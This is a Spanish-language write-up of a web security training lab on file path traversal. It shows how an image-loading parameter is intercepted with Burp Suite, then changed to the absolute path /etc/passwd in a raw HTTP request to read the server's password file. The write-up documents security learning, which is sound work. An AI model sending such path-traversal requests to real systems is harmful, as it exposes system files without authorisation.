## Lab: 
Lab: File path traversal, traversal sequences blocked with absolute path bypass

# Objetivo y vulnerabilidad:
This lab contains a path traversal vulnerability in the display of product images.

The application blocks traversal sequences but treats the supplied filename as being relative to a default working directory.

To solve the lab, retrieve the contents of the /etc/passwd file.

# Herramientas:
-Burpsuite
-Navegador
-Proxy
-repeater

## Paso a paso y Resultado
Primero que nada, entiendo que la vulnerabilidad podría llegar a estar relacionada en la url, por ende entramos al laboratorio y nos fijamos cómo está construída: https://0abb00f50322813e810516c300ef0047.web-security-academy.net/product?productId=3
Nada extraño, entonces vamos a interceptarla con el proxy y ver que tal las imagenes...

Encontramos lo siguiente:
                       <img src="/resources/images/rating1.png">
                        <div id="price">$16.10</div>
                        <img src="/image?filename=7.jpg">
                        <label>Description:</label>
                        <p>Are you one of those people who opens their mouth only to discover you say the wrong thing? If this is you then th

Enviamos al repeater, y cambiamos el GET products a :

GET /image?filename=/etc/passwd HTTP/2
Host: 0abb00f50322813e810516c300ef0047.web-security-academy.net
Cookie: session=b6B2dJujlveaD72piuzWmokxtsIS1YTb
Sec-Ch-Ua: "Chromium";v="151", "Not=A?Brand";v="99"

Lo cual nos devuelve (Evvidencia.png)

## Resultado
Identificamos una vulnerabilidad de Path Traversal en la carga de imágenes de los productos. Probamos con la ruta absoluta /etc/passwd, logrando evitar el filtro y recuperar el contenido del archivo del servidor.